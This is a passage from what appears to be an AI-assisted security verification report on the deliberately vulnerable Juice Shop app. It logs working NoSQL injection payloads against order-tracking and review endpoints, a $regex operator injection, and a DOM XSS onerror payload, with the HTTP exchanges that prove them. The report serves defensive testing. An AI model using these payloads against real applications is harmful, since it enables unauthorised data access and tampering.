⟦"totalPrice":8.96⟧: Real order data returned when injected predicate is true
```

```http
GET /rest/track-order/5267-6477814ca7bbf573' && (710203===710203) && 'x'=='x HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-6477814ca7bbf573","email":"*dm*n@j**c*-sh.*p",⟦"totalPrice":8.96⟧,"bonus":0,"products":[{"quantity":3,"name":"Apple Juice (1000ml)","price":1.99,"total":5.97,"bonus":0},{"quantity":1,"name":"Orange Juice (1000ml)","price":2.99,"total":2.99,"bonus":0}],"eta":"5","delivered":false,"_id":"hjtRD3sweSteZSFW4"}]}
```

**Attack · step 20** · `GET /rest/track-order/5267-6477814ca7bbf573%27%20%26%26%20%28710203%3D%3D%3D718870%29%20%…` as anonymous → 200, 98 bytes

```text
Test agent: Injected false predicate appended to the id
⟦"orderId":"5267-6477814ca7bbf573' && (710203===718870) && 'x'=='x"⟧: No match when injected predicate is false, id echoed back raw
```

```http
GET /rest/track-order/5267-6477814ca7bbf573' && (710203===718870) && 'x'=='x HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{⟦"orderId":"5267-6477814ca7bbf573' && (710203===718870) && 'x'=='x"⟧}]}
```

**Control · step 21** · `GET /rest/track-order/5267-6477814ca7bbf573%27%20%26%26%20%28718870%21%3D%3D710203%29%20%…` as anonymous → 200, 351 bytes

```text
Test agent: Second true predicate form, still returns the real order
```

```http
GET /rest/track-order/5267-6477814ca7bbf573' && (718870!==710203) && 'x'=='x HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-6477814ca7bbf573","email":"*dm*n@j**c*-sh.*p","totalPrice":8.96,"bonus":0,"products":[{"quantity":3,"name":"Apple Juice (1000ml)","price":1.99,"total":5.97,"bonus":0},{"quantity":1,"name":"Orange Juice (1000ml)","price":2.99,"total":2.99,"bonus":0}],"eta":"5","delivered":false,"_id":"hjtRD3sweSteZSFW4"}]}
```

**Control · step 22** · `GET /rest/track-order/5267-6477814ca7bbf573%27%20%26%26%20%28718870%21%3D%3D718870%29%20%…` as anonymous → 200, 98 bytes

```text
Test agent: Second false predicate form, no match returned
```

```http
GET /rest/track-order/5267-6477814ca7bbf573' && (718870!==718870) && 'x'=='x HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-6477814ca7bbf573' && (718870!==718870) && 'x'=='x"}]}
```

**Normal request · step 23** · `GET /rest/track-order/5267-6477814ca7bbf573` as anonymous → 200, 351 bytes

```text
Test agent: Repeat baseline
```

```http
GET /rest/track-order/5267-6477814ca7bbf573 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-6477814ca7bbf573","email":"*dm*n@j**c*-sh.*p","totalPrice":8.96,"bonus":0,"products":[{"quantity":3,"name":"Apple Juice (1000ml)","price":1.99,"total":5.97,"bonus":0},{"quantity":1,"name":"Orange Juice (1000ml)","price":2.99,"total":2.99,"bonus":0}],"eta":"5","delivered":false,"_id":"hjtRD3sweSteZSFW4"}]}
```

**Outcome · step 24** · `GET /rest/track-order/5267-6477814ca7bbf573%27%20%26%26%20%28710203%3D%3D%3D710203%29%20%…` as anonymous → 200, 351 bytes

```text
Test agent: Repeat true predicate, order data (totalPrice) obtained via injection
```

```http
GET /rest/track-order/5267-6477814ca7bbf573' && (710203===710203) && 'x'=='x HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-6477814ca7bbf573","email":"*dm*n@j**c*-sh.*p","totalPrice":8.96,"bonus":0,"products":[{"quantity":3,"name":"Apple Juice (1000ml)","price":1.99,"total":5.97,"bonus":0},{"quantity":1,"name":"Orange Juice (1000ml)","price":2.99,"total":2.99,"bonus":0}],"eta":"5","delivered":false,"_id":"hjtRD3sweSteZSFW4"}]}
```

**Control · step 25** · `GET /rest/track-order/5267-6477814ca7bbf573%27%20%26%26%20%28710203%3D%3D%3D718870%29%20%…` as anonymous → 200, 98 bytes

```text
Test agent: Repeat false predicate
```

```http
GET /rest/track-order/5267-6477814ca7bbf573' && (710203===718870) && 'x'=='x HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-6477814ca7bbf573' && (710203===718870) && 'x'=='x"}]}
```

**Control · step 26** · `GET /rest/track-order/5267-6477814ca7bbf573%27%20%26%26%20%28718870%21%3D%3D710203%29%20%…` as anonymous → 200, 351 bytes

```text
Test agent: Repeat second true predicate form
```

```http
GET /rest/track-order/5267-6477814ca7bbf573' && (718870!==710203) && 'x'=='x HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-6477814ca7bbf573","email":"*dm*n@j**c*-sh.*p","totalPrice":8.96,"bonus":0,"products":[{"quantity":3,"name":"Apple Juice (1000ml)","price":1.99,"total":5.97,"bonus":0},{"quantity":1,"name":"Orange Juice (1000ml)","price":2.99,"total":2.99,"bonus":0}],"eta":"5","delivered":false,"_id":"hjtRD3sweSteZSFW4"}]}
```

**Control · step 27** · `GET /rest/track-order/5267-6477814ca7bbf573%27%20%26%26%20%28718870%21%3D%3D718870%29%20%…` as anonymous → 200, 98 bytes

```text
Test agent: Repeat second false predicate form
```

```http
GET /rest/track-order/5267-6477814ca7bbf573' && (718870!==718870) && 'x'=='x HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-6477814ca7bbf573' && (718870!==718870) && 'x'=='x"}]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/track-order/:id` as code.
- **Test** — Recorded 22 HTTP responses, including responses to true and false conditions.
- **Result** — The response followed the Verifier's fresh control values for the declared input.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/track-order/:id
Template   5267-6477814ca7bbf573' && {{predicate}} && 'x'=='x
Responses  baseline 200, 64 B · 200, 351 B; crafted 200, 97 B · 200, 351 B · 200, 98 B

the agent said: "Using a real orderId as baseline, injecting a true/false predicate after breaking out of the quoted string should toggle whether that record is returned."
```

</details>

Cross-run key `routes/trackorder.ts|CWE-943` · files: `evidence/T-043-bbfcbf5c0cd37dac-exchanges.json`, `evidence/T-043-bbfcbf5c0cd37dac-poc.har`, `evidence/T-043-bbfcbf5c0cd37dac-nosql-where-injection-in-order-tracking-http-1.png`, `evidence/T-043-bbfcbf5c0cd37dac-nosql-where-injection-in-order-tracking-http-2.png`

##### ▫ Variant variant-002

| Result | Severity | Weakness | In the assessment report |
| --- | --- | --- | --- |
| ▫ **Not tested** | 🟠 High, unchanged | CWE-943 · injection | [F-043](../assessment/appsec-assessment-juice-shop-standard.html#t-043) |

**Why not confirmed:** Not tested: the finding was already confirmed through variant-001.

Cross-run key `routes/trackorder.ts|CWE-943`

##### ▫ Variant variant-003

| Result | Severity | Weakness | In the assessment report |
| --- | --- | --- | --- |
| ▫ **Not tested** | 🟠 High, unchanged | CWE-943 · injection | [F-043](../assessment/appsec-assessment-juice-shop-standard.html#t-043) |

**Why not confirmed:** Not tested: the finding was already confirmed through variant-001.

Cross-run key `routes/trackorder.ts|CWE-943`

<a id="t-044"></a>
#### 🟥 T-044 · NoSQL operator injection in review update — routes/updateProductReviews.ts:18

**Verified** · confidence medium · 🟠 High, unchanged

**What the test showed:** A syntax break in the declared input raised a backend engine error that its balanced counterpart did not.

**Limits:** 1 of 2 variants tested. Result based on variant variant-001. Only the cited requests are covered. Further effects such as a login bypass require separate proof.

[test details](#details-t-044)

##### 🟥 Variant variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟠 High, unchanged | CWE-943 · injection | not-reviewed | 2026-12-22 16:50 UTC | [F-044](../assessment/appsec-assessment-juice-shop-standard.html#t-044) |

**What the test showed:** NoSQL injection through id, because only a syntax break in id makes the backend fail with an engine error.

- ✓ **Why this proves it:** Only the syntax break raised a backend engine error, its balanced counterpart did not, so the backend parses the input as code.
- ✓ **All steps:** balanced '$regex', steps 6, 8: no engine error; syntax break '$regex', steps 5, 7: engine error.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** cited requests only
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `GET /rest/products/1/reviews` | account-1 | 200, 369 bytes |
| **5** | `PATCH /rest/products/reviews` | account-1 | 500, 2673 bytes |
| **6** | `PATCH /rest/products/reviews` | account-1 | 200, 41 bytes |
| **7** | `PATCH /rest/products/reviews` | account-1 | 500, 2669 bytes |
| **8** | `PATCH /rest/products/reviews` | account-1 | 200, 41 bytes |

##### Evidence images

![Evidence image evidence/T-044-3e983dbc2729929e-nosql-operator-injection-in-review-update-http-1.png](evidence/T-044-3e983dbc2729929e-nosql-operator-injection-in-review-update-http-1.png)

![Evidence image evidence/T-044-3e983dbc2729929e-nosql-operator-injection-in-review-update-http-2.png](evidence/T-044-3e983dbc2729929e-nosql-operator-injection-in-review-update-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-044-3e983dbc2729929e-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 5, whose answer is withheld or not kept; the excerpt of step 6, whose answer is withheld or not kept; the excerpt of step 7, whose answer is withheld or not kept; the excerpt of step 8, whose answer is withheld or not kept.

```text
Test agent's account: Sending a crafted $regex operator object as the review update's id field caused a MongoDB engine error when the operator syntax was malformed, and succeeded when balanced, proving the id value is passed unvalidated into the database query (CWE-943). This confirms an authenticated user can use operator objects like $ne or $regex to match and overwrite many reviews at once, bypassing the intended s…
```

**Attack · step 5** · `PATCH /rest/products/reviews` as account-1 → 500, 2673 bytes

```text
Test agent: PATCH with unbalanced $regex operator as id — backend engine error (500)
Verifier's observation: engine error
⟦"id":{"$regex":"(vrfbc8717b6d086bd54"}⟧: malformed operator object injected as id
```

```http
PATCH /rest/products/reviews HTTP/1.1

{"message":"vrfbc8717b6 injected message",⟦"id":{"$regex":"(vrfbc8717b6d086bd54"}⟧}

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 6** · `PATCH /rest/products/reviews` as account-1 → 200, 41 bytes

```text
Test agent: PATCH with balanced $regex operator as id — accepted (200)
Verifier's observation: no engine error
⟦"id":{"$regex":"vrfbc8717b6d086bd54"}⟧: balanced operator object accepted as id, confirming operator is parsed by the q…
```

```http
PATCH /rest/products/reviews HTTP/1.1

{"message":"vrfbc8717b6 injected message",⟦"id":{"$regex":"vrfbc8717b6d086bd54"}⟧}

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Attack · step 7** · `PATCH /rest/products/reviews` as account-1 → 500, 2669 bytes

```text
Test agent: Repeat of unbalanced $regex control — engine error again (500)
Verifier's observation: engine error
```

```http
PATCH /rest/products/reviews HTTP/1.1

{"message":"vrfbc8717b6 injected message","id":{"$regex":"(vrfbc8717b6d086bd54"}}

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 8** · `PATCH /rest/products/reviews` as account-1 → 200, 41 bytes

```text
Test agent: Repeat of balanced $regex control — accepted again (200)
Verifier's observation: no engine error
```

```http
PATCH /rest/products/reviews HTTP/1.1

{"message":"vrfbc8717b6 injected message","id":{"$regex":"vrfbc8717b6d086bd54"}}

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/reviews` as code.
- **Test** — Recorded 5 HTTP responses, including responses to syntax-breaking and balanced inputs.
- **Result** — A syntax break in the declared input raised a backend engine error that its balanced counterpart did not.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   PATCH /rest/products/reviews
Responses  crafted 500 · 200

the agent said: "The Verifier's control-character probe on this input, run before the declared experiment (VER-054)"
```

</details>

Cross-run key `routes/updateproductreviews.ts|CWE-943` · files: `evidence/T-044-3e983dbc2729929e-exchanges.json`, `evidence/T-044-3e983dbc2729929e-poc.har`, `evidence/T-044-3e983dbc2729929e-nosql-operator-injection-in-review-update-http-1.png`, `evidence/T-044-3e983dbc2729929e-nosql-operator-injection-in-review-update-http-2.png`

##### ▫ Variant variant-002

| Result | Severity | Weakness | In the assessment report |
| --- | --- | --- | --- |
| ▫ **Not tested** | 🟠 High, unchanged | CWE-943 · injection | [F-044](../assessment/appsec-assessment-juice-shop-standard.html#t-044) |

**Why not confirmed:** Not tested: the finding was already confirmed through variant-001.

Cross-run key `routes/updateproductreviews.ts|CWE-943`

<a id="t-040"></a>
#### 🟥 T-040 · Input in executable NoSQL predicate — routes/showProductReviews.ts:36

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟠 High, unchanged | CWE-943 · injection | not-reviewed | 2026-12-22 16:51 UTC | [F-040](../assessment/appsec-assessment-juice-shop-standard.html#t-040) |

**What the test showed:** NoSQL injection through id, because a condition added to id changes what the database query returns.

- ✓ **Why this proves it:** A server that reads the input as a plain value gives a true and a false condition the same answer; here the answer followed whether the condition held. A slower answer alone never counts.
- ✓ **All steps:** baseline input, steps 8, 13: 2 entries; true condition, steps 9, 11, 14, 16: 2 entries; false condition, steps 10, 12, 15, 17: 0 entries. The Verifier generated the values at random.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 4 | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| 5 | `GET /rest/products/1%27%20%26%26%20%28112448%3D%3D%3D112448%29%20%26%26%20%27vrffea9855f%…` | anonymous | 500, 2552 bytes |
| **8** | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| **9** | `GET /rest/products/1%20%26%26%20%28573241%3D%3D%3D573241%29/reviews` | anonymous | 200, 395 bytes |
| **10** | `GET /rest/products/1%20%26%26%20%28573241%3D%3D%3D577724%29/reviews` | anonymous | 200, 30 bytes |
| **11** | `GET /rest/products/1%20%26%26%20%28577724%21%3D%3D573241%29/reviews` | anonymous | 200, 395 bytes |
| **12** | `GET /rest/products/1%20%26%26%20%28577724%21%3D%3D577724%29/reviews` | anonymous | 200, 30 bytes |
| **13** | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| **14** | `GET /rest/products/1%20%26%26%20%28573241%3D%3D%3D573241%29/reviews` | anonymous | 200, 395 bytes |
| **15** | `GET /rest/products/1%20%26%26%20%28573241%3D%3D%3D577724%29/reviews` | anonymous | 200, 30 bytes |
| **16** | `GET /rest/products/1%20%26%26%20%28577724%21%3D%3D573241%29/reviews` | anonymous | 200, 395 bytes |
| **17** | `GET /rest/products/1%20%26%26%20%28577724%21%3D%3D577724%29/reviews` | anonymous | 200, 30 bytes |

##### Evidence images

![Evidence image evidence/T-040-input-in-executable-nosql-predicate-http-1.png](evidence/T-040-input-in-executable-nosql-predicate-http-1.png)

![Evidence image evidence/T-040-input-in-executable-nosql-predicate-http-2.png](evidence/T-040-input-in-executable-nosql-predicate-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-040-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: The id parameter of GET /rest/products/:id/reviews is spliced into a MongoDB $where JS predicate without sanitization. Appending a true boolean JS expression to id returns the same reviews as baseline; appending a false one empties the result, proving the input is executed as JavaScript code inside the database query.
```

**Normal request · step 8** · `GET /rest/products/1/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Baseline request with plain id=1 returns two reviews
```

```http
GET /rest/products/1/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"RET4WRrvDDC6RyBWk","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"YYettvyrtdTGdt2mR","liked":true}]}
```

**Attack · step 9** · `GET /rest/products/1%20%26%26%20%28573241%3D%3D%3D573241%29/reviews` as anonymous → 200, 395 bytes

```text
Test agent: id injected with true JS predicate (573241===573241) still returns the same two reviews
⟦1 && (573241===573241)⟧: attacker-controlled JS expression appended to id
⟦"data":[{"message":"One of my favorites!"⟧: true predicate preserves baseline results
```

```http
GET /rest/products/⟦1 && (573241===573241)⟧/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success",⟦"data":[{"message":"One of my favorites!"⟧,"author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"RET4WRrvDDC6RyBWk","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"YYettvyrtdTGdt2mR","liked":true}]}
```

**Outcome · step 10** · `GET /rest/products/1%20%26%26%20%28573241%3D%3D%3D577724%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: id injected with false JS predicate (573241===577724) empties the review list, proving code execution control
⟦"data":[]⟧: false predicate suppresses results, proving execution
```

```http
GET /rest/products/1 && (573241===577724)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success",⟦"data":[]⟧}
```

**Control · step 11** · `GET /rest/products/1%20%26%26%20%28577724%21%3D%3D573241%29/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Second true predicate variant (577724!==573241) again returns the full review set
```

```http
GET /rest/products/1 && (577724!==573241)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"RET4WRrvDDC6RyBWk","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"YYettvyrtdTGdt2mR","liked":true}]}
```

**Control · step 12** · `GET /rest/products/1%20%26%26%20%28577724%21%3D%3D577724%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: Second false predicate variant (577724!==577724) empties the result again
```

```http
GET /rest/products/1 && (577724!==577724)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Normal request · step 13** · `GET /rest/products/1/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Repeat baseline request confirming consistent two-review result
```

```http
GET /rest/products/1/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"RET4WRrvDDC6RyBWk","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"YYettvyrtdTGdt2mR","liked":true}]}
```

**Control · step 14** · `GET /rest/products/1%20%26%26%20%28573241%3D%3D%3D573241%29/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Repeat of true predicate #1, result set unchanged
```

```http
GET /rest/products/1 && (573241===573241)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"RET4WRrvDDC6RyBWk","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"YYettvyrtdTGdt2mR","liked":true}]}
```

**Control · step 15** · `GET /rest/products/1%20%26%26%20%28573241%3D%3D%3D577724%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: Repeat of false predicate #1, result set empty again
```

```http
GET /rest/products/1 && (573241===577724)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 16** · `GET /rest/products/1%20%26%26%20%28577724%21%3D%3D573241%29/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Repeat of true predicate #2, result set unchanged
```

```http
GET /rest/products/1 && (577724!==573241)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"RET4WRrvDDC6RyBWk","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"YYettvyrtdTGdt2mR","liked":true}]}
```

**Control · step 17** · `GET /rest/products/1%20%26%26%20%28577724%21%3D%3D577724%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: Repeat of false predicate #2, result set empty again
```

```http
GET /rest/products/1 && (577724!==577724)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/{id}/reviews` as code.
- **Test** — Recorded 12 HTTP responses, including responses to true and false conditions.
- **Result** — The response followed the Verifier's fresh control values for the declared input.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/products/{id}/reviews
Template   1 && {{predicate}}
Responses  baseline 200, 395 B; crafted 500, 2552 B · 200, 395 B · 200, 30 B

the agent said: "The id path parameter is spliced unsanitized into a MongoDB $where JS predicate as a bare numeric expression (no quoting), allowing boolean injection."
```

</details>

Cross-run key `routes/showproductreviews.ts|CWE-943` · files: `evidence/T-040-exchanges.json`, `evidence/T-040-poc.har`, `evidence/T-040-input-in-executable-nosql-predicate-http-1.png`, `evidence/T-040-input-in-executable-nosql-predicate-http-2.png` · [test details](#details-t-040)

<a id="t-042"></a>
#### 🟨 T-042 · Input in executable NoSQL predicate — routes/trackOrder.ts:18

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, confidence unavailable | 🟠 High, unchanged | CWE-943 · injection | needs-attention | 2026-12-22 16:55 UTC | [F-042](../assessment/appsec-assessment-juice-shop-standard.html#t-042) |

**Why not confirmed:** Agent stuck: it used the finding's three test plans without a proof. A new run may get further.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /rest/track-order/vrf3f9ad181'` | anonymous | 500, 2564 bytes |
| 4 | `GET /rest/track-order/vrf3f9ad181` | anonymous | 200, 55 bytes |
| 5 | `GET /rest/track-order/vrf3f9ad181%27%20%26%26%20%28751722%3D%3D%3D751722%29%20%26%26%20%2…` | anonymous | 200, 106 bytes |
| 6 | `GET /rest/track-order/vrf3f9ad181%27%20%26%26%20%28751722%3D%3D%3D755145%29%20%26%26%20%2…` | anonymous | 200, 106 bytes |
| 7 | `GET /rest/track-order/vrf3f9ad181%27%20%26%26%20%28755145%21%3D%3D751722%29%20%26%26%20%2…` | anonymous | 200, 106 bytes |
| 8 | `GET /rest/track-order/vrf3f9ad181%27%20%26%26%20%28755145%21%3D%3D755145%29%20%26%26%20%2…` | anonymous | 200, 106 bytes |
| 9 | `GET /rest/track-order/vrf3f9ad181` | anonymous | 200, 55 bytes |
| 10 | `GET /rest/track-order/vrf3f9ad181%27%20%26%26%20%28751722%3D%3D%3D751722%29%20%26%26%20%2…` | anonymous | 200, 106 bytes |
| 11 | `GET /rest/track-order/vrf3f9ad181%27%20%26%26%20%28751722%3D%3D%3D755145%29%20%26%26%20%2…` | anonymous | 200, 106 bytes |
| 12 | `GET /rest/track-order/vrf3f9ad181%27%20%26%26%20%28755145%21%3D%3D751722%29%20%26%26%20%2…` | anonymous | 200, 106 bytes |
| 13 | `GET /rest/track-order/vrf3f9ad181%27%20%26%26%20%28755145%21%3D%3D755145%29%20%26%26%20%2…` | anonymous | 200, 106 bytes |
| 17 | `GET /rest/track-order/vrf3f9ad181` | anonymous | 200, 55 bytes |
| 23 | `GET /rest/track-order/vrf3f9ad181` | anonymous | 200, 55 bytes |
| 24 | `GET /rest/track-order/vrf3f9ad181%27%20%26%26%20%28function%20f%28d%29%7Breturn%20Date.no…` | anonymous | 500, 2570 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/track-order/:id` as code.
- **Test** — Recorded 14 HTTP responses, including responses to true and false conditions. Request entries without a recorded response: 1.
- **Result** — the controls stopped at step 24, where control 'delayed #1' got HTTP 500: the template does not form a valid statement there.
- **Verdict** — 🟡 **Undecided.** Agent stuck: it used the finding's three test plans without a proof.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/track-order/:id
Template   vrf3f9ad181' && {{predicate}} && 'vrf3f9ad181'=='vrf3f9ad181
Responses  baseline 200, 55 B; crafted 200, 106 B · 500, 2570 B

the agent said: "The id path param is spliced unescaped into a MongoDB $where JS predicate; a true predicate matches every document (returning multiple orders) while a false predicate matches none, proving server-side JS evaluation of attacker input."

experiment check: the controls stopped at step 24, where control 'delayed #1' got HTTP 500: the template does not form a valid statement there
```

</details>

Cross-run key `routes/trackorder.ts|CWE-943` · files: `evidence/T-042-poc.har` · [test details](#details-t-042)

<a id="t-097"></a>
#### 🟨 T-097 · NoSQL operator injection in review like — routes/likeProductReviews.ts:25

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, confidence unavailable | 🟡 Medium, unchanged | CWE-943 · injection | not-reviewed | 2026-12-22 16:56 UTC | [F-097](../assessment/appsec-assessment-juice-shop-standard.html#t-097) |

**Why not confirmed:** Agent stuck: it used the finding's three test plans without a proof. A new run may get further.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /rest/products/1/reviews` | account-1 | 200, 369 bytes |
| 4 | `POST /rest/products/reviews` | account-1 | 400, 24 bytes |
| 5 | `POST /rest/products/reviews` | account-1 | 404, 21 bytes |
| 6 | `POST /rest/products/reviews` | account-1 | 400, 24 bytes |
| 7 | `POST /rest/products/reviews` | account-1 | 404, 21 bytes |
| 10 | `POST /rest/products/reviews` | account-1 | 404, 21 bytes |
| 13 | `POST /rest/products/reviews` | account-1 | 200, 476 bytes |
| 14 | `POST /rest/products/reviews` | account-1 | 403, 23 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/reviews` as code.
- **Test** — Recorded 8 HTTP responses, including responses to syntax-breaking and balanced inputs.
- **Result** — the controls stopped at step 14, where control 'true #1' was refused (HTTP 403).
- **Verdict** — 🟡 **Undecided.** Agent stuck: it used the finding's three test plans without a proof.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /rest/products/reviews
Responses  baseline 404, 21 B · 200, 476 B; crafted 400 · 404 · 403, 23 B

the agent said: "The id field in POST /rest/products/reviews is used unvalidated as _id in findOne/update; a NoSQL $in operator can match a real review (producing a like-count update, 200) while a non-matching literal returns 404, for account-2 which has not yet liked this review."

experiment check: the controls stopped at step 14, where control 'true #1' was refused (HTTP 403)
```

</details>

Cross-run key `routes/likeproductreviews.ts|CWE-943` · files: `evidence/T-097-poc.har` · [test details](#details-t-097)

### Cross-Site Scripting (XSS)

<a id="t-035"></a>
#### 🟥 T-035 · DOM XSS from search query trusted as HTML — search-result.component.ts:146

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report | Evidence review |
| --- | --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, high confidence | 🟠 High, unchanged | CWE-79 · XSS | not-reviewed | 2026-12-22 17:05 UTC | [F-035](../assessment/appsec-assessment-juice-shop-standard.html#t-035) | 3 open evidence issues |

**What the test showed:** Cross-site scripting, because a script sent in the request ran in the browser.

- ✓ **Why this proves it:** The browser showed a dialog with the Verifier's random marker. Only a script that ran can produce it; a payload that is merely reflected in the answer does not count.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **1** | `browser GET /#/search?q=<img src=x onerror=alert('vrf5b758d3c'.concat('46fe9995'))>` | anonymous | 200, 9984 bytes, marker executed, 42 requests |

##### Exploit in the application

![Application screenshot evidence/T-035-dom-xss-from-search-query-trusted-as-html.png](evidence/T-035-dom-xss-from-search-query-trusted-as-html.png)

```text
